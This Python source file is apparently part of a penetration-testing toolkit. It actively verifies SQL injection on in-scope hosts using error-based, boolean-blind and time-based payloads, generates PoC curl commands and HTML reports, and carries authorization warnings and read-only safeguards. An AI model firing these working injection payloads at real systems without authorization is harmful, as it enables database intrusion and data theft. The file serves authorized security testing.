#!/usr/bin/env python3
"""verify/sqli.py -- active SQL-injection verification against an UNDERTOW
engagement's own recon output.

    python3 verify/sqli.py <engagement_folder> [--timeout 10] [--delay 0.2]
                           [--max-candidates 50] [--no-time] [--time-delay 5]
                           [--time-repeats 2]

This is a separate, explicitly-invoked tool, not part of the default
Stage 0-11 pipeline (see verify/common.py's module docstring and CLAUDE.md's
"verify/" section for why that split exists). It sends real injection probes
at in-scope hosts -- make sure the engagement's authorization actually covers
active exploitation testing, not just recon, before running this against a
real client target.

Method: three escalation tiers per (url, param) candidate, cheapest and
lowest-noise first -- never a blind payload dump. All payloads are read-only
(AND/OR conditions, SLEEP/WAITFOR/pg_sleep timing, quote breakout); there is
no UNION SELECT data extraction and no stacked modification here.

  1. Error-based. Five single-character breakout probes (', ", `, ), \\)
     appended to the parameter's existing value (or a synthetic base for POST
     params, which arjun reports by name only), one request each. A probe
     "hits" when the response contains a known DB error-signature string
     (DB_ERROR_SIGNATURES below, modelled on sqlmap's xml/errors.xml) that
     the clean baseline response never showed and that isn't just our own
     payload reflected back. A hit is CONFIRMED only when (a) the identical
     probe reproduces the signature on a second request -- a one-off app
     crash unrelated to SQL is exactly what this rules out -- and (b) a
     benign control probe (base + " ", SQL-neutral in both quoted and
     numeric context -- "!" is itself a SQL syntax error in a numeric value,
     which false-blocked numeric-context params) does NOT produce the same
     signature, i.e. the error is quote-caused, not "this endpoint DB-errors
     on any odd input". The classic `''` double-single-quote "repair" is
     sent too, but recorded as supporting information only, never as a
     gate: on a genuinely vulnerable string-context endpoint base+'' often
     ALSO errors (MySQL/MSSQL tokenize `'1'''` as two adjacent string
     literals -> syntax error), so requiring it to be clean would reject
     real findings. See CLAUDE.md's verify/ section for the full reasoning.

  2. Boolean-based blind, only if tier 1 was inconclusive. True/false
     condition pairs appended to the base value, as a genuine three-way
     comparison (baseline, true, false) -- never just "differs from
     baseline", which ordinary response jitter satisfies:
       AND pairs (confirmation-grade):  base' AND '1'='1 / base' AND '1'='2
                                       base AND 1=1     / base AND 1=2
       OR pairs (report-grade only):    base' OR '1'='1  / base' OR '1'='2
                                       base OR 1=1       / base OR 1=2
     The AND pairs carry the textbook signal: AND a tautology doesn't
     change the row set, so true == baseline while false diverges. (The
     OR-true condition *widens* the row set, so it can't satisfy the
     true==baseline leg whenever more than one row matches -- which is also
     why the SQLi cheatsheet says to avoid OR 1=1 when you hold a valid
     value.) A strict AND signal must re-verify -- the false payload is
     resent and must stay divergent -- before anything is "confirmed". The
     OR pairs produce the inverse shape (false == baseline, true diverges):
     real enough to report, but its divergence leg can have innocent causes
     (e.g. a WAF page triggered by one payload variant), so it gets
     needs_manual_review, never confirmed.

  3. Time-based blind, last resort only (--no-time skips it; slow and
     noisy). One (sleep, control) pair per dialect -- the control is the
     same payload with the delay zeroed, so the deliberate delay is the only
     difference between them:
       MySQL:      base' AND SLEEP(5)-- -              control: SLEEP(0)
       MSSQL:      base'; WAITFOR DELAY '0:0:5'--      control: 0:0:0
       PostgreSQL: base' AND (SELECT 1 FROM pg_sleep(5))-- -
     PostgreSQL note: the widely copy-pasted `' || pg_sleep(5)-- -` form
     never actually sleeps on real PostgreSQL -- pg_sleep() returns void
     and `'x' || void` is an immediate "operator does not exist" type
     error, no delay. (That error text IS one of tier 1's signatures, so a
     strict-PG deployment surfaces there instead.) The subquery-FROM form
     `(SELECT 1 FROM pg_sleep(5))` sleeps then yields a row, and is what
     this tool sends. Confirmed only when at least --time-repeats sleep
     samples EACH take >= 90% of the requested delay AND >= 2x the slower
     of (control, baseline) -- a single slow response is never evidence;
     real-world jitter and the target's own slow endpoints produce
     one-sample false positives.

There is no browser-confirmation equivalent for SQLi (no DOM to watch
fire) -- the reproduce / three-way / repeat discipline above is what
replaces it, which is why "confirmed" never rests on a single sample.

Output: Loot/verification/sqli/sqli_verification.txt (human-readable),
Loot/verification/sqli/sqli_verification.json (structured), and
Loot/verification/sqli/all_findings.html (one self-contained overview of
every confirmed finding with screenshot, parameter, one-click PoC URL and a
link to its per-finding poc.html), plus one folder per confirmed finding
under Loot/verification/sqli/ in the target engagement folder.
"""
from __future__ import annotations

import argparse
import base64
import difflib
import html
import json
import re
import shlex
import sys
import time
from pathlib import Path
from urllib.parse import urlsplit, parse_qsl

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


# --------------------------------------------------------------- DB error signatures

# Ordered specific -> generic; the first pattern whose match is *new* (absent
# from the baseline body, and not our own payload reflected back) wins and
# its engine becomes the db_engine_guess. Modelled on sqlmap's xml/errors.xml
# -- all of this is well-documented public knowledge about each engine's
# error output.
DB_ERROR_SIGNATURES: list[tuple[str, re.Pattern]] = [
    # MySQL / MariaDB
    ("mysql", re.compile(r"you have an error in your sql syntax", re.I)),
    ("mysql", re.compile(r"check the manual that (?:corresponds to|fits) your mysql", re.I)),
    ("mysql", re.compile(r"mysql(?:i)?_(?:query|fetch\w*|connect|select_db|num_rows|real_escape_string)\s*\(", re.I)),
    ("mysql", re.compile(r"supplied argument is not a valid mysql", re.I)),
    ("mysql", re.compile(r"valid mysql result", re.I)),
    ("mysql", re.compile(r"mysqlsyntaxerrorexception", re.I)),
    ("mysql", re.compile(r"SQLSTATE\[42000\]")),
    # PostgreSQL
    ("postgresql", re.compile(r"\bpg_(?:query|exec|send_query|execute)\b", re.I)),
    ("postgresql", re.compile(r"pg::(syntaxerror|error)", re.I)),
    ("postgresql", re.compile(r"psqlexception", re.I)),
    ("postgresql", re.compile(r"valid postgresql result", re.I)),
    ("postgresql", re.compile(r"unterminated quoted string", re.I)),
    ("postgresql", re.compile(r"error:\s*syntax error at or near", re.I)),
    # Strict-PG type error produced by the (never-sleeping) '|| pg_sleep'
    # payload form -- see the tier-3 note in the module docstring.
    ("postgresql", re.compile(r"operator does not exist", re.I)),
    # Microsoft SQL Server
    ("mssql", re.compile(r"unclosed quotation mark", re.I)),
    ("mssql", re.compile(r"incorrect syntax near", re.I)),
    ("mssql", re.compile(r"microsoft (?:ole db provider for sql server|sql native client)", re.I)),
    ("mssql", re.compile(r"(?:microsoft )?odbc sql server driver", re.I)),
    ("mssql", re.compile(r"sqlserver jdbc driver", re.I)),
    ("mssql", re.compile(r"system\.data\.sqlclient", re.I)),
    ("mssql", re.compile(r"\bmssql_query\s*\(", re.I)),
    # Oracle
    ("oracle", re.compile(r"\bORA-\d{5}\b")),
    ("oracle", re.compile(r"quoted string not properly terminated", re.I)),
    ("oracle", re.compile(r"oracle\.jdbc", re.I)),
    ("oracle", re.compile(r"oracleexception", re.I)),
    # SQLite
    ("sqlite", re.compile(r"sqlite3?\.operationalerror", re.I)),
    ("sqlite", re.compile(r'near "[^"]{0,60}": syntax error', re.I)),
    ("sqlite", re.compile(r"\bsqlite3?_exec", re.I)),
    ("sqlite", re.compile(r"system\.data\.sqlite", re.I)),
    ("sqlite", re.compile(r"sqliteexception", re.I)),
    # Generic SQL-error text (engine not identifiable from the message)
    ("generic", re.compile(r"sql syntax (?:error|exception)", re.I)),
    ("generic", re.compile(r"\bsqlexception\b", re.I)),
    ("generic", re.compile(r"\bdatabaseerror\b", re.I)),
]


def scan_db_error(body: str, baseline_body: str, payload: str) -> dict | None:
    """First known DB error signature that appears in `body` but NOT in the
    baseline body and NOT as our own payload echoed back -- either of those
    makes the "signature" meaningless as probe-caused evidence."""
    for engine, rx in DB_ERROR_SIGNATURES:
        m = rx.search(body)
        if not m:
            continue
        matched = m.group(0)
        if matched in baseline_body:
            continue
        if matched in payload:
            continue
        return {"engine": engine, "match": matched.strip()[:120]}
    return None


# --------------------------------------------------------------- response comparison

SIM_THRESHOLD = 0.98


def similarity(a: str, b: str) -> float:
    if a == b:
        return 1.0
    matcher = difflib.SequenceMatcher(None, a, b, autojunk=False)
    # quick_ratio() is an upper bound on ratio(): if even the cheap estimate
    # is below the threshold, the real ratio is too -- skip the expensive
    # pass. Threshold sits above ordinary page jitter (rotating nonces,
    # timestamps) but below any real boolean content flip.
    quick = matcher.quick_ratio()
    if quick < SIM_THRESHOLD:
        return quick
    return matcher.ratio()


def capture(resp: requests.Response) -> dict:
    return {
        "status": resp.status_code,
        "length": len(resp.text),
        "elapsed": resp.elapsed.total_seconds(),
        "text": resp.text,
    }


def similar(cap_a: dict, cap_b: dict) -> bool:
    """Two responses count as 'the same' when status codes match and the
    bodies are >= 98% similar (NOT a raw content-length equality -- a page
    that echoes the parameter value, or carries a rotating CSRF token, is
    length-different on every request while still being 'the same page')."""
    if cap_a["status"] != cap_b["status"]:
        return False
    return similarity(cap_a["text"], cap_b["text"]) >= SIM_THRESHOLD


# --------------------------------------------------------------- request helpers

def base_value_for(cand: "common.Candidate") -> str:
    """The parameter's existing value from the harvested URL when there is
    one (the cheatsheet's 'valid value' to break-and-repair against); a
    synthetic '1' otherwise (arjun reports POST params by name only, and
    params.txt entries may reference a param the URL doesn't carry)."""
    if cand.method == "GET":
        for k, v in parse_qsl(urlsplit(cand.url).query, keep_blank_values=True):
            if k == cand.param and v:
                return v
    return "1"


def send_probe(session, cand: "common.Candidate", hosts: set[str], value: str,
               timeout: float) -> tuple[dict | None, str | None]:
    """Send `value` as this candidate's parameter value. Returns
    (capture, error) with exactly one of them None. POST deliberately does
    NOT follow redirects (unlike xss.py's POST path): a POST 302 to an
    off-scope host would carry our request out of scope, and the comparison
    tiers only need *consistent* responses, which a raw 302 gives anyway."""
    try:
        if cand.method == "POST":
            resp = session.post(
                cand.url.split("?", 1)[0], data={cand.param: value},
                timeout=timeout, allow_redirects=False,
            )
        else:
            test_url = common.set_param(cand.url, cand.param, value)
            if not common.is_inscope_url(test_url, hosts):
                return None, "out-of-scope after set_param"
            resp = common.get_inscope(session, test_url, hosts, timeout=timeout)
    # ValueError alongside RequestException: requests parses a redirect
    # Location header even when allow_redirects=False, and a payload-mangled
    # Location raises ValueError (not a RequestException) -- see
    # common.get_inscope's docstring for the live case that found this.
    except (requests.exceptions.RequestException, ValueError) as exc:
        return None, str(exc)
    return capture(resp), None


# --------------------------------------------------------------- tier 1: error-based

BREAKOUT_PROBES = ["'", '"', "`", ")", "\\"]
# Control probe: a suffix that is SQL-neutral in BOTH numeric and string
# context. The original "!" control false-blocked every numeric-context
# param: `WHERE id = 1!` is itself an SQL syntax error, so the control
# produced the same DB-error signature as the quote probe and the tier
# refused to confirm (Northstar V-001/V-002/V-003 fell through to tier 2
# unnecessarily). A trailing space is a valid SQL continuation in either
# context (`1 ` / `'1 '`), so it stays clean for a genuinely quote-caused
# error while still catching a page that DB-errors on any input at all.
NONQUOTE_CONTROL = " "


def run_error_tier(session, cand, hosts, base, baseline, timeout, delay) -> dict:
    summary: dict = {"probes": [], "confirmed": None, "review": None}
    for ch in BREAKOUT_PROBES:
        time.sleep(delay)
        payload = base + ch
        cap, err = send_probe(session, cand, hosts, payload, timeout)
        rec = {"char": ch, "payload": payload}
        if err:
            rec["error"] = err
            summary["probes"].append(rec)
            continue
        sig = scan_db_error(cap["text"], baseline["text"], payload)
        rec.update({
            "status": cap["status"], "length": cap["length"],
            "status_anomaly": cap["status"] >= 500 and baseline["status"] < 500,
            "signature": sig,
        })
        summary["probes"].append(rec)
        if not sig:
            continue

        # Confirmation pass, only for a probe that hit.
        time.sleep(delay)
        cap2, err2 = send_probe(session, cand, hosts, payload, timeout)
        reproduced = (err2 is None and cap2 is not None and
                      scan_db_error(cap2["text"], baseline["text"], payload) is not None)

        time.sleep(delay)
        ctrl_payload = base + NONQUOTE_CONTROL
        capc, errc = send_probe(session, cand, hosts, ctrl_payload, timeout)
        ctrl_sig = (errc is None and capc is not None and
                    scan_db_error(capc["text"], baseline["text"], ctrl_payload))

        # Informational only -- never a gate (see module docstring).
        time.sleep(delay)
        repair_payload = base + "''"
        capr, errr = send_probe(session, cand, hosts, repair_payload, timeout)
        repair_sig = (errr is None and capr is not None and
                      scan_db_error(capr["text"], baseline["text"], repair_payload))

        hit = {
            "char": ch, "payload": payload, "engine": sig["engine"], "match": sig["match"],
            "reproduced": reproduced,
            "control_payload": ctrl_payload, "control_signature": ctrl_sig,
            "repair_payload": repair_payload, "repair_signature": repair_sig,
        }
        rec["hit"] = hit
        if reproduced and not ctrl_sig:
            summary["confirmed"] = hit
            return summary
        if reproduced and ctrl_sig:
            # The endpoint DB-errors on arbitrary punctuation too: the error
            # page isn't quote-caused, so this isn't ours to confirm.
            summary["review"] = {**hit, "reason": "same DB error signature for the "
                              "non-quote control input -- error page not quote-caused"}
            return summary
        if summary["review"] is None:
            summary["review"] = {**hit, "reason": "error signature did not reproduce "
                              "on a second identical request (one-off, not confirmed)"}
    return summary


# --------------------------------------------------------------- tier 2: boolean-based blind

# (name, true_suffix, false_suffix, shape) -- suffixes append to the base
# value. AND pairs carry confirmation-grade signal; OR pairs are the
# inverse shape and only ever escalate to needs_manual_review.
BOOL_PAIRS = [
    ("and_quoted",  "' AND '1'='1", "' AND '1'='2", "strict"),
    ("and_numeric", " AND 1=1",     " AND 1=2",     "strict"),
    ("or_quoted",   "' OR '1'='1",  "' OR '1'='2",  "loose"),
    ("or_numeric",  " OR 1=1",      " OR 1=2",      "loose"),
]


def run_boolean_tier(session, cand, hosts, base, baseline, timeout, delay) -> dict:
    summary: dict = {"pairs": [], "confirmed": None, "review": None}
    for name, t_sfx, f_sfx, shape in BOOL_PAIRS:
        time.sleep(delay)
        t_payload, f_payload = base + t_sfx, base + f_sfx
        cap_t, err_t = send_probe(session, cand, hosts, t_payload, timeout)
        cap_f, err_f = send_probe(session, cand, hosts, f_payload, timeout)
        if err_t or err_f:
            summary["pairs"].append({"name": name, "shape": shape,
                                     "true_payload": t_payload, "false_payload": f_payload,
                                     "error": err_t or err_f})
            continue

        sim_t_base = similar(cap_t, baseline)
        sim_f_base = similar(cap_f, baseline)
        sim_t_f = similar(cap_t, cap_f)
        rec = {
            "name": name, "shape": shape,
            "true_payload": t_payload, "false_payload": f_payload,
            "true_like_baseline": sim_t_base,
            "false_like_baseline": sim_f_base,
            "true_like_false": sim_t_f,
        }

        if shape == "strict" and sim_t_base and not sim_f_base:
            # Textbook three-way signal. Confirm: the divergent false leg
            # must still be divergent on a fresh request -- a single-sample
            # difference is indistinguishable from response jitter.
            time.sleep(delay)
            cap_f2, err_f2 = send_probe(session, cand, hosts, f_payload, timeout)
            if err_f2 is None and cap_f2 is not None and not similar(cap_f2, baseline):
                rec["confirmed_false_reproducible"] = True
                summary["confirmed"] = rec
                summary["pairs"].append(rec)
                return summary
            rec["confirmed_false_reproducible"] = False
            if summary["review"] is None:
                summary["review"] = {**rec, "reason": "true/false/baseline three-way signal "
                                  "seen once, but the false leg did not stay divergent on a "
                                  "resend (jitter, not confirmed)"}
        elif shape == "loose" and sim_f_base and not sim_t_base:
            # Inverse (OR) shape: false == baseline, true diverges. The
            # divergence can have innocent causes, so report, don't confirm.
            rec["inverse_signal"] = True
            if summary["review"] is None:
                summary["review"] = {**rec, "reason": "OR-shape signal only (false == "
                                  "baseline, true diverges) -- report-grade, not "
                                  "confirmation-grade"}
        summary["pairs"].append(rec)
    return summary


# --------------------------------------------------------------- tier 3: time-based blind

def time_payload_pairs(delay_s: float) -> list[tuple[str, str, str]]:
    """Quoted (string-context) and unquoted (numeric-context) variants per
    dialect -- mirrors BOOL_PAIRS' and_quoted/and_numeric split. A quoted
    payload against a numeric-context param (no surrounding quotes in the
    app's own query) breaks on the stray quote before ever reaching the
    sleep call, so skipping the numeric variant would silently miss a real
    numeric-context time-based finding entirely (caught via offline testing
    against a synthetic numeric-context endpoint -- see CLAUDE.md)."""
    return [
        ("mysql", f"' AND SLEEP({delay_s:g})-- -", "' AND SLEEP(0)-- -"),
        ("mysql_numeric", f" AND SLEEP({delay_s:g})-- -", " AND SLEEP(0)-- -"),
        ("mssql", f"'; WAITFOR DELAY '0:0:{delay_s:g}'--", "'; WAITFOR DELAY '0:0:0'--"),
        ("mssql_numeric", f"; WAITFOR DELAY '0:0:{delay_s:g}'--", "; WAITFOR DELAY '0:0:0'--"),
        ("postgresql", f"' AND (SELECT 1 FROM pg_sleep({delay_s:g}))-- -",
         "' AND (SELECT 1 FROM pg_sleep(0))-- -"),
        ("postgresql_numeric", f" AND (SELECT 1 FROM pg_sleep({delay_s:g}))-- -",
         " AND (SELECT 1 FROM pg_sleep(0))-- -"),
    ]


def run_time_tier(session, cand, hosts, base, baseline, timeout, delay,
                  time_delay: float, repeats: int) -> dict:
    summary: dict = {"attempts": [], "confirmed": None}
    req_timeout = max(timeout, time_delay + 10)
    floor = 0.9 * time_delay
    margin_base = max(baseline["elapsed"], 0.001)

    for dialect, s_sfx, c_sfx in time_payload_pairs(time_delay):
        s_payload, c_payload = base + s_sfx, base + c_sfx
        time.sleep(delay)
        cap_c, err_c = send_probe(session, cand, hosts, c_payload, req_timeout)
        if err_c:
            summary["attempts"].append({"dialect": dialect, "sleep_payload": s_payload,
                                       "control_payload": c_payload, "error": err_c})
            continue
        control_s = cap_c["elapsed"]
        margin = 2 * max(control_s, margin_base)

        samples: list[float] = []
        passed = True
        for _ in range(repeats):
            time.sleep(delay)
            cap_s, err_s = send_probe(session, cand, hosts, s_payload, req_timeout)
            if err_s:
                passed = False
                break
            samples.append(cap_s["elapsed"])
            if not (cap_s["elapsed"] >= floor and cap_s["elapsed"] >= margin):
                passed = False
                break  # a non-delayed sample already fails this dialect; no
                       # point spending more seconds proving it

        rec = {"dialect": dialect, "sleep_payload": s_payload, "control_payload": c_payload,
               "control_elapsed_s": round(control_s, 3),
               "sleep_samples_s": [round(s, 3) for s in samples]}
        if passed and samples:
            rec.update({
                "floor_s": round(floor, 2), "margin_s": round(margin, 3),
                "timing_delta_s": round(sum(samples) / len(samples) - control_s, 3),
            })
            summary["confirmed"] = rec
            summary["attempts"].append(rec)
            return summary
        rec["passed"] = False
        summary["attempts"].append(rec)
    return summary


# --------------------------------------------------------------- output

def build_poc_curl(cand: "common.Candidate", payload: str) -> str:
    """Same one-liner convention as xss.py's build_poc_curl (kept a local
    copy here rather than importing from a sibling script, matching the
    verify/ folder's standalone-script pattern)."""
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={payload}')} {shlex.quote(base)}")
    url = common.set_param(cand.url, cand.param, payload)
    return f"curl -sk {shlex.quote(url)}"


def _safe_text(s: str) -> str:
    """Escape control characters before writing to the human-readable .txt
    report -- ported verbatim from xss.py (a raw embedded NUL turns the
    whole file into something every text tool treats as binary)."""
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
img.shot{display:block;max-width:100%;border:1px solid var(--border);border-radius:6px;margin-top:8px}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    """One self-contained overview of every confirmed SQLi finding (screenshot
    embedded as a data URI, parameter, one-click PoC URL where it is a GET,
    and a link to its per-finding poc.html). Sits in the same directory as
    the per-finding folders."""
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        shot = ""
        if r.get("screenshot"):
            p = root / r["screenshot"]
            try:
                data = base64.b64encode(p.read_bytes()).decode("ascii")
                shot = f'<img class="shot" src="data:image/png;base64,{data}" alt="screenshot">'
            except OSError:
                pass
        actions = []
        if r.get("poc_url"):
            actions.append(
                f'<a class="btn primary" href="{html.escape(r["poc_url"], quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        tech = html.escape(str(r.get("technique") or ""))
        engine = (f' &middot; engine guess <code>{html.escape(r["db_engine_guess"])}</code>'
                  if r.get("db_engine_guess") else "")
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">confirmed</span>
      <span class="badge ev">{tech}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))}{engine}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("poc_curl") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
    {shot}
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed SQLi findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed SQLi findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed SQLi findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def build_poc_html(cand: "common.Candidate", row: dict) -> str:
    """A standalone, professional PoC document for one confirmed SQLi
    finding -- unlike xss.py's, there is no live-executing exploit markup
    here (no DOM to drive): the "Proof of Concept" is the PoC curl command
    plus the actual evidence (error text / boolean true-false diff / timing
    delta) that confirmed it, shown as reference text, not something that
    runs when the file is opened."""
    host = urlsplit(cand.url).hostname or cand.url
    technique = row["technique"]
    esc_param = html.escape(cand.param)
    esc_url = html.escape(cand.url)
    esc_curl = html.escape(row["poc_curl"])
    esc_payload = html.escape(row["evidence_payload"])

    if technique == "error":
        evidence_text = (
            f"Appending <code>{esc_payload}</code> to the parameter triggers a "
            f"{html.escape(row['db_engine_guess'] or 'recognizable')} database error "
            "(confirmed: the identical probe reproduced the error on a second request, and "
            "a non-quote control input did not produce it -- the error is quote-caused, not "
            "an endpoint that errors on any odd input)."
        )
        description = (
            f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} is vulnerable "
            f"to error-based SQL injection against a {html.escape(row['db_engine_guess'] or 'SQL')} "
            "backend. Unsanitized input reaches the SQL query, and a single breakout character "
            "is enough to surface the database's own error message in the response."
        )
    elif technique == "boolean":
        true_payload = html.escape(row.get("boolean_true_payload", ""))
        evidence_text = (
            f"A true condition (<code>{true_payload}</code>) produces a different page than a "
            f"false condition (<code>{esc_payload}</code>) -- confirmed as a genuine three-way "
            "signal (baseline/true/false), with the divergent false-condition response "
            "reproduced on a resend, ruling out ordinary response jitter."
        )
        description = (
            f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} is vulnerable "
            "to boolean-based blind SQL injection. The parameter value controls a boolean "
            "condition evaluated by the underlying SQL query, confirmed by a reproducible "
            "true/false content difference with no SQL error ever surfacing to the client."
        )
    else:  # time
        delta = row.get("timing_delta_s")
        evidence_text = (
            f"Appending <code>{esc_payload}</code> delays the response by "
            f"~{delta}s relative to a zero-delay control, reproduced across repeated samples "
            f"each independently meeting both the requested-delay floor and a margin over the "
            "baseline/control timing -- a single slow response was never treated as evidence."
        )
        description = (
            f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} is vulnerable "
            f"to time-based blind SQL injection against a "
            f"{html.escape((row['db_engine_guess'] or 'SQL').removesuffix('_numeric'))} backend. "
            "No error or content difference is visible, but the parameter value reaches a "
            "SQL engine that can be made to delay its own response on command."
        )

    impact = (
        "An attacker can use this injection point to enumerate or exfiltrate database contents "
        "(via blind boolean/time-based extraction techniques, or direct data extraction if the "
        "query context allows it), bypass authentication/authorization logic built on SQL "
        "conditions, or in some configurations escalate further via engine-specific stacked "
        "queries or file read/write functions. All payloads sent to produce this PoC are "
        "strictly read-only (no UNION extraction, no writes, no stacked queries) -- further "
        "exploitation was not attempted and should proceed only under this engagement's written "
        "authorization for active data extraction."
    )

    poc_block = (
        f"<pre><code>{esc_curl}</code></pre>"
        f"<p>{evidence_text}</p>"
    )

    steps = [
        "Run the PoC command above from a terminal with network access to the target "
        "(reproduces the confirming request standalone).",
        "Compare the response against a baseline request using the parameter's original value.",
        {
            "error": "Observe the database error text in the response body.",
            "boolean": "Observe the page content/row-count differ between the true and false "
                      "payload (swap the PoC's payload for the true one above to see the flip).",
            "time": "Observe the delayed response time relative to an un-delayed control request.",
        }[technique],
    ]
    environment = [
        "curl (or any HTTP client)",
        f"Target: {html.escape(host)}",
        f"DB engine (guessed): {html.escape((row.get('db_engine_guess') or 'unknown').removesuffix('_numeric'))}",
    ]

    evidence_block = ""
    if row.get("screenshot"):
        evidence_block = (
            '<div class="evidence"><h3>Evidence</h3>'
            "<p>Screenshot of the server's response to the PoC request:</p>"
            '<img src="screenshot.png" alt="SQLi PoC response screenshot"></div>'
        )

    return common.render_poc_html(
        title=f"SQL Injection ({technique}) PoC - {host}",
        vuln_type=f"SQL Injection ({technique}-based)",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity="Critical" if technique == "error" else "High",
        description=description, impact=impact, poc_block=poc_block,
        steps=steps, environment=environment, evidence_block=evidence_block,
    )


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/sqli.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-time", action="store_true",
                    help="skip tier 3 (time-based blind) entirely -- slow and noisy")
    ap.add_argument("--time-delay", type=float, default=5.0,
                    help="seconds of delay for time-based payloads (default 5)")
    ap.add_argument("--time-repeats", type=int, default=2,
                    help="sleep samples required to confirm time-based (default 2, minimum 2)")
    args = ap.parse_args()
    if args.time_repeats < 2:
        print("error: --time-repeats must be >= 2 -- a single slow response is never evidence",
              file=sys.stderr)
        return 1

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/sqli.py sends live SQL-injection probes at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "sqli", hosts)
    if not candidates:
        print("no SQLi candidates found (checked Loot/vuln_candidates/sqli.txt, "
              "Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    browser_ok = common.browser_available()
    if not browser_ok:
        print("[*] no chromium+chromedriver found -- confirmed findings get a PoC curl + poc.html, "
              "no screenshot")

    session = common.build_session()
    report_rows = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        time.sleep(args.delay)
        base = base_value_for(cand)
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url} param={cand.param} "
              f"(source: {cand.source}, base value: {base!r})")

        row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "base_value": base,
            "confirmed": False, "verdict": None, "technique": None,
            "db_engine_guess": None, "evidence_name": None, "evidence_payload": None,
            "poc_curl": None, "timing_delta_s": None, "review_reason": None,
            "screenshot": None, "poc_html": None,
        }

        time.sleep(args.delay)
        baseline, berr = send_probe(session, cand, hosts, base, args.timeout)
        if berr or baseline is None:
            row.update(verdict="request_error", error=berr or "no baseline response")
            print(f"    -> baseline request error: {row['error']}")
            report_rows.append(row)
            continue
        print(f"    -> baseline: status={baseline['status']} length={baseline['length']} "
              f"elapsed={baseline['elapsed']:.2f}s")

        # ---- tier 1: error-based
        err_sum = run_error_tier(session, cand, hosts, base, baseline, args.timeout, args.delay)
        row["error_tier"] = err_sum
